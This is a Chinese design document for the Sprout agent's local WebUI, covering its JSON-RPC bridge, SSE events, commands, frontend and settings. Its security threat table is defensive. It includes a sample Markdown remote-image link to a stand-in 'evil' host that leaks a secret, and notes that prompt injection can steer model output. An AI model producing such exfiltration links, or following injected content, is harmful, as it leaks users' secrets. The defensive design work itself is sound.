# M4：WebUI（设计）

状态：已实现（2026-11-23），实现与本文的出入见 §13。

`sprout web` 在本机起一个 HTTP 服务，浏览器打开就能用 Sprout：对话、看工具与子代理进度、管理会话、切换模型和思考档位。
它和 TUI、`sprout run`、`sprout serve` 一样，只是内核的又一个外壳，共用同一套装配、工具、会话记录和配置。

## 1. 目标与范围

M4 做：

- 对话：发送（文字 + 图片，支持粘贴与拖拽）、取消、流式正文与思维链、工具卡片、子代理与后台任务卡片、每轮统计。
- 会话：新建、列表（按工作目录分组、搜索、重命名、删除）、恢复、会话树（切换分支、改问某一轮）、手动压缩。
- 模型与思考档位：列表与切换，和 TUI 的 `/model`、`/effort` 是同一套实现。
- 设置（`/settings`）：外观、对话、快捷按钮、模型、工作区等，见 §7.3。
- MCP 的 elicitation 表单与 sampling 确认框。
- 排队：生成中提交的消息排队，当前这批工具执行完后交给模型（与 TUI 一致）。
- 多个标签页同时打开时看到的是同一个会话、同一份进度。
- 前端打包进 `sprout` 可执行文件，不需要另装任何东西；Termux 上用手机浏览器打开 `127.0.0.1` 也能用。

M4 不做（之后要做需要另行确认）：

- 网页终端、文件浏览与编辑。
- 同一进程里并行跑多个会话（见 §9）。
- `/mcp`、`/skills`、`/tools` 这类配置面板：`sprout serve` 目前没有对应的方法，先在 TUI 里操作。
- 用户账号、HTTPS、公网访问。
- 权限模块（审批流）：仍按 `AGENTS.md`，默认完全权限。

## 2. 技术选型

| 部分 | 选择 |
| --- | --- |
| 前端 | 原生 HTML / DOM + TypeScript + CSS Modules，pnpm 管理依赖，Vite 构建 |
| 后端 | Go 标准库 `net/http`，不引入 Web 框架 |
| 状态存储 | 不新增数据库；会话仍是 JSONL，界面偏好存在浏览器 `localStorage` |

### 2.1 为什么不用 Gin

Go 1.22 起 `http.ServeMux` 支持按方法和路径参数路由（`mux.HandleFunc("POST /api/rpc", h)`、`r.PathValue("id")`），
WebUI 后端需要的其余部分（JSON 编解码、恢复 panic、访问日志、单页应用回退、SSE 刷新）都是几行到十几行的标准库代码。

WebUI 的接口很少：业务方法全部复用 `sprout serve` 的 JSON-RPC（§4），HTTP 层只有 4 个端点加静态文件（§5.1）。
Gin 的路由组、参数绑定和校验在这里用不上，却会在 `go.mod` 里带进二十多个间接依赖
（以前的 sproutai-web 项目就是 sonic、validator、go-toml、protobuf、ugorji 等），
按 `AGENTS.md`「架构边界」的依赖成本规则不划算。

### 2.2 为什么不用 SQLite

- `AGENTS.md` 的硬约束：不引入 SQLite 驱动。纯 Go 的 `modernc.org/sqlite` 能在 Termux 上编译，但同样在禁止之列，而且体积和编译时间都很可观。
- 需要存的东西用不上数据库：会话已经是 JSONL，列表、搜索、重命名、删除、会话树都有现成实现；
  以前的 sproutai-web 里 SQLite 只有两张键值表，存头像地址和置顶会话。
- 界面偏好（主题、侧栏开合、思维链默认展开）是每个浏览器自己的，放 `localStorage`。
  以后确实需要跨设备共享的设置，再加一个数据目录里的 `webui.jsonc`，走 `config` 包现有的 JSONC 读写。

### 2.3 浏览器通信

`fetch` 发送同源 `POST /api/rpc`，统一带上 §6 要求的请求头。区分未登录、HTTP 错误、JSON-RPC 错误和没有正文的 `202`。事件流用浏览器的 `EventSource` 接 SSE。

## 3. 架构

```
浏览器（多个标签页）
   │  POST /api/rpc   （JSON-RPC 请求、对服务端请求的回答）
   │  GET  /api/events（SSE：通知、服务端请求、快照）
   ▼
internal/webui ── 鉴权与来源检查 ── bridge（按行收发 JSON-RPC） ──┐
                                                                  │ io.Pipe，两个方向各一条
cmd/sprout/web.go ─ 装配 app ─ rpc.Server（与 sprout serve 同一个） ┘
                                    │
                                 内核（agent、会话记录、MCP …）
```

- **每个 WebUI 实例一个运行时**：前台 `sprout web` 与后台 `sprout web start` 都装配独立的 app，在一对 `io.Pipe` 上跑一个 `rpc.Server`。后台实例与 Cron 在同一进程中，但不共享对话或 Agent。
  WebUI 不重新实现任何业务逻辑，`docs/rpc.md` 就是它的接口文档。
- **`internal/webui` 只懂 JSON-RPC 的行**：它不 import 内核和 `internal/rpc`，只读写按行分隔的 JSON-RPC 消息，加上鉴权、SSE 和静态文件。
  所以以后要换成「每个会话起一个 `sprout serve` 子进程」（§9），只需要把管道换成子进程的 stdin / stdout，bridge 不用改。
  这也符合 README 里「WebUI 优先通过 RPC 接入内核」的原则。
- **所有标签页共用一个 `rpc.Server`**：同一时刻只有一个活动会话、最多一轮在进行，和 TUI 一样。任何标签页都能发起操作，
  事件广播给所有标签页；一轮进行中另一个标签页再 `turn/start` 照常得到 `-32001`，界面提示「正在进行」并提供排队。

### 3.1 bridge

bridge 是 `internal/webui` 的核心，职责：

1. **请求关联**：浏览器 `POST` 来的请求，bridge 把 `id` 改写成自己的 `web-N` 再写进管道，等到同一 `id` 的响应后改回原 `id` 作为 HTTP 响应返回。
   这样不同标签页各自从 1 编号也不会冲突。`session/compact` 这种结束后才回响应的方法，HTTP 请求就一直等着，客户端不设超时。
2. **广播**：管道里读到的通知（`event`、`notice`）和服务端请求（`mcp/elicit`、`mcp/sample`）发给所有 SSE 连接，每条带一个递增的序号。
3. **服务端请求**：回答由某个标签页 `POST` 回来（只有 `result` / `error`、没有 `method`），bridge 原样写进管道，`rpc.Server` 按 `id` 对应；
   先到的回答生效，后到的被 `rpc.Server` 丢弃。bridge 随后广播一条 `resolved {id}`，其他标签页关掉对应的表单。
   没有标签页连着时请求照样等着，快照里带上它，重新打开页面就能回答；收到 `request/cancelled` 时只关闭对应表单，主轮结束不关闭后台子代理的请求。
4. **能力声明**：bridge 启动时自己发一次 `initialize`，声明 `{elicitation: true, sampling: true}`。浏览器发来的 `initialize`
   bridge 会把 `capabilities` 改写成同样的值再转发，避免某个标签页把能力关掉、让其他标签页收不到表单。
5. **快照**（§4.3）：维护当前会话的历史事件和这一轮已经推送过的事件，新标签页或断线重连时一次性发给它。

### 3.2 前端打包

- 前端源码在仓库根的 `web/`（独立的 pnpm 项目），`vite build` 输出到 `internal/webui/dist/`，用 `go:embed` 嵌进可执行文件。
- `internal/webui/dist/` 里只提交一个 `placeholder.html`，其余构建产物在 `.gitignore` 里。
  没有构建前端时 `go build ./...` 照样成功，`sprout web` 打开后显示占位页，说明这是没带前端的开发构建、怎么构建。
  这样 Go 侧的构建、测试、交叉编译和 `go install` 都不依赖 Node。
- 发布时 `tools/release` 先跑 `pnpm --dir web install --frozen-lockfile` 和 `pnpm --dir web build`，再交叉编译；没有 pnpm 时报错停下（可用 `-web=false` 跳过，只在明确不要前端时用）。
- 不嵌字体，用系统字体栈（中文回退到系统自带的黑体 / 苹方 / 思源）。前端产物目标：未压缩不超过 1.5 MB。
  sproutai-web 的 13 MB 静态资源里 11 MB 是字体，`sprout` 现在约 27 MB，不值得为字体多出四成。

## 4. 协议

浏览器和服务端之间说的就是 `docs/rpc.md` 的 JSON-RPC，只是换了传输（§5）。为 WebUI 需要给 `sprout serve` 补三处，
它们对编辑器插件等其他客户端同样有用，改完同步更新 `docs/rpc.md`：

### 4.1 `turn/start` 接受图片数据

浏览器拿不到本地路径，`images[]` 的每一项除了现有的 `{path}`，也可以是 `{data, name?}`：`data` 是 base64（不含 `data:` 前缀），
`name` 只用于展示。之后走同一套 `media` 处理：按内容嗅探类型、超限自动缩放、读不了时整个请求返回 `-32602`。
单张图片的大小上限由 `media` 决定，整个请求另受 `POST /api/rpc` 的请求体上限约束（§5.1）。

### 4.2 `turn/queue`：排队

`turn/queue {text, images?}`（参数同 `turn/start`）在一轮进行中把输入排进队列，结果是 `{queued}`（队列里现在有几条）。规则和 TUI 一致：

- 内核在当前这批工具执行完后取走全部排队输入（`Input.Queued`），每条推一个 `user.queued` 事件；模型给最终答案时还没被取走的，
  在这一轮的 `turn.finished` 之后由服务端按顺序作为新的一轮自动开始（各自有 `turn.started` 和新的轮号）。
- 空闲时调用等同 `turn/start`，结果是 `{turn}`：客户端以为还在忙、其实这一轮刚结束时不用重发。`turn/cancel` 不清空队列：取消的是这一轮的回答，不是这些提问。
- `turn/unqueue` 清空队列，结果是 `{removed}`。
- 队列变化推一个 `queue` 通知 `{items: [{text, images}]}`（`images` 只有 `name`、`mediaType`、`bytes`，不带 base64），所有标签页据此显示排队条。

### 4.3 `session/current` 与快照

`session/current` 返回当前会话 `{id, path, turns, events}`，`events` 与 `session/resume` 相同（按会话文件重放，不带 `turn`）。
只在空闲时可调，忙碌时返回 `-32001`；还没有任何提问时 `events` 为空数组。

bridge 用它维护快照：

- **历史**：启动时、收到 `turn.finished` 或压缩成功后，bridge 调一次 `session/current`，把结果存为历史。
  这次调用撞上新的一轮（返回 `-32001`，比如排队的输入已经自动开始）时，保留旧历史，暂存的事件也不清，等下一次空闲再刷新，快照仍然完整。
- **切换**：`session/resume`、`session/navigate` 的成功响应已有 `path` 与 `events`，直接按读循环顺序更新历史并广播快照，不重复读取文件。页面为这两个方法发送 `Prefer: return=minimal`，成功时 HTTP 的 `result` 只返回 `{notice}`，完整历史走 SSE。不带这个头的请求、错误响应和 `sprout serve` 协议不变。`session/new` 成功后立即广播空历史；指定了 `cwd` 时，同一份快照里包含新的工作区信息。失败时不改历史。
- **这一轮**：忙碌期间推送的 `event` 通知按顺序暂存；同一次模型调用的 `message.delta` / `reasoning.delta` 在它的 `message.completed` 到达后丢掉，只留完整消息，暂存不会无限增长。
- **其他状态**：`initialize` 的结果（刷新历史时一并重新调用，模型、档位、工具列表变了也能跟上）、排队内容、还没被回答的服务端请求。

新标签页连上 SSE 时，第一条消息就是 `snapshot {seq, sessionPath, info, history, live, queue, requests}`。`sessionPath` 是当前会话文件路径，尚未落盘时为空。前端先用同一个 reducer（§7.2）依次应用 `history` 与 `live`，
再接着处理之后的实时消息。断线重连时浏览器会带上 `Last-Event-ID`：缺的消息还在 bridge 的环形缓冲里（最近 2000 条）就只补发缺的，
否则重新发一份快照，前端整体重建。

### 4.4 SSE 消息

`GET /api/events` 的每条消息都是 `id: <seq>`、`event: <类型>`、`data: <JSON>`：

| event | data |
| --- | --- |
| `snapshot` | 见 §4.3 |
| `info` | `initialize` 的结果，更新当前模型、档位、工具和启动提示 |
| `rpc` | 管道里读到的一条通知或服务端请求，原样转发（`{"jsonrpc":"2.0","method":"event","params":{…}}` 等） |
| `resolved` | `{id}`：某个服务端请求已经被回答，其他标签页关掉对应的表单 |
| `ping` | `{}`，每 20 秒一次，防止中间代理断开空闲连接 |

内置页面使用 `GET /api/events?history=slots`。每条连接独立保留 4 个历史槽位，只缓存 64 KiB 到 8 MiB 的历史，按写入顺序轮换。首次发送时快照带 `historySlot` 和 `history`；只有历史 JSON 逐字节相同时，才省略 `history`，由页面从该槽位取回。`sessionPath`、`live`、排队、表单等仍取自本次快照。重连时双方清空槽位，普通 `/api/events` 客户端始终收到完整快照。

## 5. 命令行与 HTTP

```
sprout web [--data-dir DIR] [--addr HOST:PORT] [--open=false] [-c | --resume ID] [--effort 档位]
sprout web start [同上选项]
sprout web status|stop|restart [--data-dir DIR]
```

- 默认监听 `0.0.0.0:3939`，本机和局域网都需要登录令牌。端口被占用时报错退出并提示换端口，不自动换（书签和已打开的页面会对不上）。
- 启动后在终端打印带令牌的地址（§6），并默认用 `platform.OpenURL` 打开浏览器；打不开时只打印地址。
- 常用设置写在数据目录的 `webui.jsonc`（首次运行生成带注释的模板，§5.2），命令行参数优先于它。
- `-c` / `--resume` / `--effort` 与 `sprout serve` 相同。
- 前台 Ctrl+C 退出：取消进行中的一轮，最多等 5 秒让会话记录写完，关闭所有 SSE 连接，退出码 130。
- `web start` 在当前项目启动后台 WebUI，自动启动或复用同一数据目录的 `serve`。每个数据目录只托管一个 WebUI，重复启动不会替换现有会话。工作目录来自发起命令的终端，环境变量来自常驻进程；在命令端打开浏览器。若 Web 启动失败，常驻进程和定时调度仍保留。
- `web status` 只显示 PID、地址和工作目录。`web restart` 沿用目前选中的工作目录和显式参数（切换到其他目录后不再使用原来的恢复选择器），重新读取配置、装配 Agent 并轮换令牌，不继承内存状态。`web stop` 只关托管实例；`serve stop` 关闭全部托管服务。常驻进程下次启动不自动恢复 Web，前台 Web 独立运行。
- 日志照旧写数据目录的 `logs/`；终端只打印地址、监听失败这类启动信息，以及每次有新标签页通过鉴权（便于发现异常访问）。

### 5.1 端点

| 方法与路径 | 作用 |
| --- | --- |
| `GET /auth?token=…` | 校验令牌，种下 Cookie，`303` 跳到 `/`（地址栏里就不再留着令牌） |
| `POST /api/rpc` | 请求体是一条 JSON-RPC 消息。是请求时，HTTP 响应体就是它的 JSON-RPC 响应（HTTP 状态总是 200，错误在 `error` 里）；是通知或对服务端请求的回答时返回 `202`，没有响应体 |
| `GET /api/events` | SSE，见 §4.4 |
| `GET /api/files/{path…}` | 会话里的图片（用户附图、工具结果图片），`path` 是事件里的 `images[].path`，相对会话文件所在目录 |
| 其他 `GET` | 前端静态文件；找不到的路径返回 `index.html`（单页应用路由） |

- `/api/files` 只允许读数据目录 `sessions/` 下 `*.images/` 目录里的文件：路径按 `filepath` 清理后必须仍在其中，不跟随符号链接，
  按扩展名只放行图片类型，响应带 `X-Content-Type-Options: nosniff`。
- 静态文件：带哈希的 `assets/*` 设 `Cache-Control: public, max-age=31536000, immutable`，`index.html` 设 `no-cache`，升级后刷新即可拿到新前端。
- `POST /api/rpc` 的请求体上限 32 MB（够放几张图片的 base64），超过返回 `413`。

### 5.2 `webui.jsonc`

```jsonc
{
  // 默认允许局域网凭令牌访问；仅限本机时改成 127.0.0.1:3939（见 §6.2）。
  "addr": "0.0.0.0:3939",
  // 启动后自动用默认浏览器打开页面。
  "openBrowser": true,
  // 额外放行的来源，只在开发前端时需要（Vite 开发服务器）。
  "allowOrigins": [],
}
```

- 和其他配置文件一样是 JSONC，写错时启动报错并指出位置；文件不存在或为空时写入模板。模板与 `examples/webui.example.jsonc` 由测试保证一致。
- `addr` 必须是 `host:port`；`allowOrigins` 的每一项必须是 `http://` 或 `https://` 开头、不带路径的来源。
- 界面偏好（主题、侧栏）不放这里，存在浏览器的 `localStorage`。

## 6. 安全

Sprout 默认完全权限：能调 WebUI 接口的人就能让模型执行任意命令、读写任意文件。所以 WebUI 的接口按「远程执行入口」来防，
不按普通网页来防。sproutai-web 同时具备监听 `0.0.0.0`、CORS 设成 `*`、WebSocket 不校验 `Origin`、没有鉴权、有执行命令的接口这几个条件，
等于把 shell 开放给了同一局域网的设备和浏览器里打开的任何网页，这些都不能照搬。

### 6.1 威胁与对策

| 威胁 | 对策 |
| --- | --- |
| 未授权设备直接访问 | 通配监听限制 TCP 对端地址（§6.2）；所有 `/api/*` 都要有效令牌 Cookie |
| 本机其他用户或程序访问端口 | 令牌：每次启动用 `crypto/rand` 生成 32 字节随机值，只打印在启动它的终端里，不写日志、不落盘 |
| 浏览器里打开的恶意网页跨站调用（CSRF） | Cookie 设 `SameSite=Strict`；`POST` 必须带 `Origin` 且与请求的 `Host` 同源（`Origin == "http://" + Host`），还必须带自定义头 `X-Sprout: 1`（跨站请求带自定义头需要预检，而服务端不回任何 CORS 头，预检必然失败） |
| DNS 重绑定（恶意域名解析到本机） | 所有请求校验 `Host`：只接受回环地址、`localhost`、监听地址（通配时见 §6.2）以及显式放行的开发来源主机，端口也要匹配；不对的直接 `421` |
| 读取 SSE 事件流 | `/api/events` 同样要 Cookie 和 `Host` 校验；`EventSource` 是同源请求，Cookie 自动带上 |
| 模型输出里的 HTML / 脚本（提示注入可以控制模型输出） | Markdown 渲染关掉原始 HTML，结果再过一遍 DOMPurify；链接加 `rel="noopener noreferrer"`、`target="_blank"` |
| 用远程图片把数据带出去（`![](https://evil/?q=密钥)`） | 回答里的远程图片不自动加载，渲染成可点击的链接；只显示 `/api/files` 下的会话图片。CSP 的 `img-src` 也不放行外部地址，渲染层漏掉时浏览器同样拦下 |
| 读会话目录以外的文件 | `/api/files` 的路径限制（§5.1） |
| 页面被别的网站嵌进 iframe 诱导点击 | 所有响应带 `X-Frame-Options: DENY` 与 CSP `frame-ancestors 'none'` |

另外：

- 令牌比较用 `subtle.ConstantTimeCompare`。Cookie 名 `sprout_session`，`HttpOnly`、`Path=/`，不设 `Secure`（没有 HTTPS）。
- CSP：`default-src 'self'; img-src 'self' data: blob:; style-src 'self' 'unsafe-inline'; connect-src 'self'; frame-ancestors 'none'`。前端不内联脚本。
- 不提供 CORS。开发时 Vite 跑在另一个端口、把 `/api` 代理到 Go 服务，在 `webui.jsonc` 的 `allowOrigins` 里写上 `http://localhost:5173` 显式放行这一个来源：
  它的 `Origin` 和 `Host` 加进白名单，令牌照样要。对浏览器来说请求是发给 Vite 的同源请求，所以仍然不需要 CORS。

### 6.2 局域网访问

默认监听 `0.0.0.0:3939`，自动打开本机回环地址。其他设备用终端打印的「局域网」链接登录；有多块网卡时选与设备同一网络的地址。每次启动令牌都会更换。旧配置不会自动改写，已有 `webui.jsonc` 时按需修改 `addr`；仅本机使用可指定 `--addr 127.0.0.1:3939`。

通配监听只接受来自回环、私网或链路本地地址的 TCP 连接请求，不采信转发头；`Host` 白名单也只加入这些范围内的本机网卡地址。该检查按地址范围判断，不区分物理局域网、VPN 和代理。令牌与来源校验照旧生效。**HTTP 不加密，拿到令牌的人可以在本机执行任意命令。** 只在可信网络使用，不要将端口转发到公网。

## 7. 前端

### 7.1 目录

```
web/
  package.json          # "packageManager": "pnpm@…" 锁定版本；pnpm-lock.yaml 随仓库提交
  vite.config.ts        # build.outDir = ../internal/webui/dist；开发时把 /api 与 /auth 代理到 127.0.0.1:3939
  src/
    main.ts, App.ts     # 挂载和清理、事件分派、协调面板与会话切换
    protocol/           # docs/rpc.md 的 TypeScript 类型：方法参数与结果、event 的各个 kind、服务端请求
    api/                # fetch（同源、带 X-Sprout 头）与按方法封装的 RPC 调用；EventSource 连接与重连
    state/              # 纯函数 reducer：快照与事件 → 界面状态，不读写 DOM
    lib/                # DOM 节点、Markdown 净化、格式化、主题和偏好
    components/
      Shell.ts          # 页面布局、顶栏、抽屉、提示和登录说明
      transcript/       # 会话视图、分块渲染、用户消息、Markdown、思考、工具和子代理卡片
      composer/         # 输入框、图片粘贴与拖拽、斜杠命令菜单、排队条、发送与取消
      sidebar/          # 会话列表（按工作目录分组、搜索、重命名、删除）、会话树
      status/           # token、上下文占用、速度、运行阶段
      dialogs/          # 设置、elicitation 表单、sampling 确认
    styles/             # CSS 变量（浅色 / 深色）、全局重置；组件样式都用 *.module.css
```

浏览器运行时只引入 marked、DOMPurify、highlight.js（只注册常用语言）。开发依赖为 Vite、TypeScript、Vitest、jsdom。
各组件创建并持有自己的 DOM 节点，向上提供更新方法和操作回调。外部文本通过文本节点插入，Markdown 转成 HTML 后先净化再显示。

### 7.2 状态：一个 reducer 管全部事件

实时收到的事件与重新加载出来的历史共用同一套对话状态处理：

- 事件有明确的顺序保证（`docs/events.md` §3），`session/current` / `session/resume` 重放出的也是同一种事件。
- 所以前端只有一个纯函数 `reduce(state, wireEvent) → state`，实时事件和历史事件都走它，和 TUI 的 `replay` 复用 `onEvent` 是同一个思路。
  切换会话、导航到分支、收到新快照时，从空状态开始把 `events` 依次喂进去。
- reducer 不发请求、不碰 DOM，用 vitest 拿真实的事件序列（从 `sprout serve` 录下来的 JSON 行）做快照测试。
- `api/events.ts` 按动画帧合并增量。`Transcript.ts` 按条目引用跳过未变化的行，生成中的回答只解析当前消息。`Markdown.ts` 只缓存已完成并净化的结果，最多 128 条、原文和 HTML 合计 200 万字符。
- 长对话每 8 条一块，先画末尾，再用 `IntersectionObserver` 挂载视口上下 500 px 内的块。离开视口后保留实测高度，`ResizeObserver` 在跟随底部时适应输入框和内容高度变化。
- `Views.ts` 在标签页内保留当前和最近三个会话的视图（包括滚动位置和折叠状态）。点击后立即切到目标草稿，可继续输入；有缓存时预览正文，首次打开时显示会话标题。会话切换请求串行执行，等待期间只保留最后一次选择。中间快照更新已确认的会话，不打断预览；目标快照到达才允许发送。恢复失败时回到最后确认的会话。已落盘会话的未发送草稿独立于视图缓存，不写入浏览器存储。
- 侧栏切换列表与会话树时保留两个面板，不重复拉取。会话结束后刷新列表，树在快照或轮次结束时失效、可见时才读取。

各类事件在界面上的对应，以 TUI 为准：

| 事件 | 界面 |
| --- | --- |
| `turn.started` / `user.queued` | 用户消息；排队中的消息显示在输入框上方的排队条里，被取走后移进对话 |
| `reasoning.delta` / `message.delta` / `message.completed` | 思维链（默认折叠，显示耗时与 token）与回答 |
| `tool.requested` / `tool.finished` | 工具卡片：`name(参数摘要)`；状态行写成功或失败（失败带退出码）、行数、耗时、结果占的 token（`tokensEst`）；错误状态只显示「失败」，点击标题或状态在下方展开完整报错；输出与报错均去掉 ANSI 控制序列 |
| `tool.finished` 的 `background` / `background.finished` | 卡片显示「后台运行中」，结束后换成结果，对话末尾补一行说明 |
| `subagent` | 挂在对应 `agent` 卡片下：工具调用列表与用量。卡片允许发送补充消息和取消后台任务（`subagent/send`、`subagent/cancel`），主轮结束后仍保留后台状态，收到 `background.finished` 再更新原卡片 |
| `usage` | 状态栏的 token、上下文占用；子代理的用量计入 token 总量，不计入主上下文。RPC 同时提供子模型单价快照 |
| `retrying` / `compacted` / `interrupted` / `error` | 提示行（黄 / 灰 / 红） |
| `turn.finished` | 结束本轮，显示每轮统计（耗时、首字、速度、token） |

### 7.3 观感

在运行 Sprout 的 Windows 电脑上点侧栏「新会话」，直接打开系统的「选择文件夹」窗口（`IFileOpenDialog` 的文件夹模式），从当前工作区开始。确认后用 `session/new` 新建，取消则保留原会话和草稿，不再弹网页窗口。原生窗口在独立的 STA 线程运行，同一实例只允许同时打开一个，不占用 RPC 读循环。

Web 桥按 TCP 对端判断是否本机访问，不信任转发头。局域网远端及其他平台使用网页选择器，浏览的是运行 Sprout 的电脑上的文件夹，不上传内容。可从盘符、主目录或最近项目右侧的箭头逐级浏览，再点「在此新建会话」。各平台也可用 `/new` 在当前目录新建，或 `/new 绝对路径` 指定目录。

切换会重新装配项目配置，所有连接到同一 WebUI 的标签页共享当前会话和工作区。恢复历史会话仍沿用当前工作目录，跨目录恢复会给出提示。

新会话把输入框放在页面中央，默认的快捷按钮「了解项目」「审查改动」「排查问题」只向草稿追加文字，不自动发送。开始对话后输入框移到底部，正文和输入框共用阅读宽度。

在对话页按 `Ctrl+V`（macOS 为 `⌘V`）即可把剪贴板里的截图或图片文件加入当前草稿，无需先点击输入框。支持 PNG、JPEG、GIF 和 WebP；看到缩略图后可继续输入、移除或直接发送。搜索框、其他编辑区和弹窗里的粘贴不受影响。

回答旁的复制按钮复制整段 Markdown；代码块仍能单独复制。桌面会话侧栏和设置分类栏均可拖动右侧分隔线调整宽度，双击恢复默认。聚焦分隔线后，左右方向键每次调整 8 px（按住 Shift 为 1 px），Home / End 调到最窄 / 最宽，Enter 恢复默认。会话侧栏仍可收起；窄屏使用抽屉或顶部分类，不显示分隔线。顶栏的目录名和提示数量都能打开工作区详情；连接异常、无法对话和轮内错误仍直接显示。

从侧栏底部的「设置」、窄屏或侧栏收起时的顶栏齿轮、输入框的 `/settings` 打开设置。改动即时生效，按 Esc 或点遮罩关闭，不清空草稿。MCP 请求优先于设置弹窗，处理完后回到原分类。

| 分类 | 内容与作用范围 |
| --- | --- |
| 外观 | 默认跟随系统，可固定浅色或深色；保留之前的 `sprout.theme` 偏好。界面密度默认「标准」，选「紧凑」缩小侧栏、对话、输入框和设置页的间距，保留字号与内容宽度。对话字号可选 14、16、18 px，「内容宽度」滑块同步调整正文和输入框的最大宽度（720–1920 px，默认 892 px），拖到最右或点「铺满」可随窗口宽度自动伸缩。原先开启宽屏阅读的浏览器保留 1080 px。 |
| 对话 | 默认 Enter 发送，可改为 Ctrl / ⌘ + Enter；Shift + Enter 始终换行。可调整思考结束后默认展开、工具输出与文件改动预览、底部用量显示。关闭预览仍可手动展开。 |
| 快捷按钮 | 添加、编辑或删除新会话按钮，可自定义名称、图标和多行提示词，用上下箭头调整顺序。删空后不显示按钮，点「恢复默认」可换回最初的三个按钮。 |
| 模型 | 按渠道商分组，可添加和删除渠道商、拉取模型、手动添加或删除模型和编辑参数，也可折叠分组、按供应商筛选和搜索。输入框工具栏可直接快速切换；`/model` 或 `/effort` 仍打开完整设置。运行中不能切换模型，思考档位从下一次模型请求生效。切换结果由服务端保存，同一服务的标签页共享。 |
| 工作区 | 只读展示当前工作目录、数据目录、模型、版本、可用工具与启动提示。 |
| 上下文 | `/context` 查看窗口、压缩线、分类占用与工具定义；`/context 256k`、`/context off` 修改全局上限。 |
| 记忆 | `/memory` 分层编辑、删除和整理全局与项目记忆，保存前校对原文。 |
| 子代理 | `/agents` 按全局和项目级列出当前加载的子代理类型、来源、模型和说明；另可查看运行中的任务、发送补充消息或取消单个后台任务。 |
| 工具 | `/tools` 查看是否接入并启停内置、外部工具。 |
| 插件 | `/plugins` 查看组件、切换插件和重载插件目录。 |
| MCP | 查看来源、传输方式、连接状态与协议版本；支持重新连接，可开关服务端，展开后可独立开关工具。 |
| Skills | 查看技能来源、描述、路径或加载问题，可启停已注册的技能和重新扫描。 |
| Hooks | 查看生效的事件、匹配条件、来源目录、执行方式和超时；不展示命令及参数。 |
| AGENTS.md | 只显示全局和当前工作目录的说明，不向上查找。可直接编辑，文件缺失时可新建。 |

**快速切换**：点输入框下方的模型名，在弹出的列表中按渠道商或模型名搜索、直接选择，勾号标记当前项。点思考程度只显示当前模型支持的档位。方向键选择、Enter 确认，Esc 或点外部收起；不改动输入草稿。需要编辑配置时，点模型菜单底部的「管理模型」。

**管理模型**：在现有供应商旁点「拉取模型」，或点「添加渠道商」填写名称、接口协议、API 地址和密钥后拉取。也可以不选模型，直接点「保存渠道商」，以后再添加模型。「管理」只打开已保存的设置，不主动联网。服务端按协议请求 `baseUrl` 下的 `/models`，用本地 models.dev 缓存补全缺少的参数；未查到的参数沿用 Sprout 默认值。拉取不删除未返回的已选模型，也不会覆盖已填写的参数。可展开「参数」修改上下文、最大输出、工具、识图和 Chat 协议的输出参数名；拉取值与原值不同时可选「采用拉取值」。

**删除**：模型行右侧的垃圾桶只删除该模型，最后一个模型删除后保留渠道和密钥。渠道行的「删除渠道商」会移除本地连接配置、保存的密钥及该渠道的全部模型，不受搜索筛选影响。两种操作都要确认，使用 `model/delete` 写回，不调用远端接口。删除当前模型或所在渠道前须先切换；若涉及默认或快捷模型，确认框会提示将对应引用改为当前模型。

「全选」「全不选」只影响当前筛选结果。取消勾选会在「应用」时移除该模型，当前、默认和快捷模型不可取消。保存通过 `model/save` 局部更新 `models.jsonc` 并立即重新加载；拉取或取消不写文件。已有密钥不会回传浏览器，密钥留空表示保留；新密钥随配置保存在本机，局域网 HTTP 访问时只在可信网络中输入。修改地址不能复用原密钥，绑定了环境变量的供应商换地址请另行添加。

记忆、工具、插件、MCP、Skills、Hooks 和 AGENTS.md 均按「全局」「项目级」上下分组，中间以横线分隔。插件提供的 MCP、技能和钩子归入所属插件的分组。内置与外部工具只读取全局 `tools.jsonc`，项目级 MCP 工具在 MCP 页管理。分组只影响显示，不改变配置优先级或钩子执行顺序。

工具、插件、MCP、Skills 和 Hooks 第一次打开时调用 `settings/list`，同一次弹窗内切换复用结果，可手动刷新。工具、插件、MCP 与技能开关通过 `settings/set` 写回所属配置并重建 agent，运行中禁用开关；插件提供的 MCP 和技能跟随插件开关。Hooks 显示本次启动的快照，修改原文件后需重启。

AGENTS.md 通过 `instructions/list` 读取磁盘内容，`instructions/save` 保存；记忆与 AGENTS.md 共用纯文本编辑器，支持 Ctrl / ⌘ + S 保存。切换设置标签保留草稿，保存冲突时保留输入。成功后当前会话下轮生效。

状态栏从 `initialize` 读取实际生效的上下文窗口和当前会话费用（含子代理），不再为了窗口大小单独拉取全部模型。

外观与对话偏好、快捷按钮、桌面侧栏开合状态及两个侧栏各自的宽度保存在本浏览器的 `localStorage`，不改服务端配置；浏览器不允许存储时仅当前页面生效。主题变量在 `styles/global.css`，图标和首页插画在 `components/icons.ts`，动效遵循系统的减弱动态效果设置。

### 7.4 交互任务

在会话行点归档按钮即可移入归档区，当前会话需先切走。侧栏「归档」或 `/archive` 查看并移回；`/resume` 打开普通列表。`/title` 让模型给当前会话起标题，`/title all` 补齐本目录未命名的会话。确认 `/tidy` 后模型只检查本目录未命名、最多三轮的非当前会话，将无用会话归档而非删除。可在状态栏查看进度，停止后保留已完成的改动。

输入 `/` 补全命令和当前启用的技能，内置命令优先。`/技能名 任务` 由服务端展开，`/etc/hosts` 等未知输入仍作为普通提问。`/goal`、`/loop`、`/plan` 经 [RPC](rpc.md) 调用与 TUI 相同的 Go 逻辑，任务栏显示进度和停止入口。服务端负责续轮，**关掉标签页不会停止任务**，不需要保持浏览器唤醒。可用 `/goal stop` 或 `/loop stop` 结束。

计划模式下输入任务或修改意见只读调研，点「查看计划」或输入 `/plan run` 阅读磁盘全文，默认继续讨论。确认执行时服务端复核原文，外部编辑后需重新打开。`/plan stop` 退出并保留文件。

顶栏时钟或 `/cron` 打开定时任务面板。列表、新建、暂停、恢复、立即运行、日志和删除走已有的 `cron/*`；带参数的命令用 Go 解析，删除前确认。前台 Web 需要另有常驻服务，`sprout web start` 会自动启动或复用它。

### 7.5 开发流程

```bash
go run ./cmd/sprout web --data-dir ./data/.sprout --open=false   # 后端；webui.jsonc 的 allowOrigins 里加上 http://localhost:5173
pnpm --dir web dev                                                 # 前端，打开终端里打印的地址，把端口换成 5173
```

`pnpm --dir web build` 后 `go build ./cmd/sprout` 就带上新前端。

## 8. 后端代码与测试

```
internal/webui/
  server.go     # ServeMux、中间件（Host 校验、鉴权、来源检查、请求体上限、recover、安全响应头）
  auth.go       # 令牌、/auth、Cookie
  bridge.go     # JSON-RPC 行的收发、id 改写与关联、广播、服务端请求、快照、环形缓冲
  sse.go        # /api/events
  files.go      # /api/files
  static.go     # go:embed dist、单页应用回退、缓存头
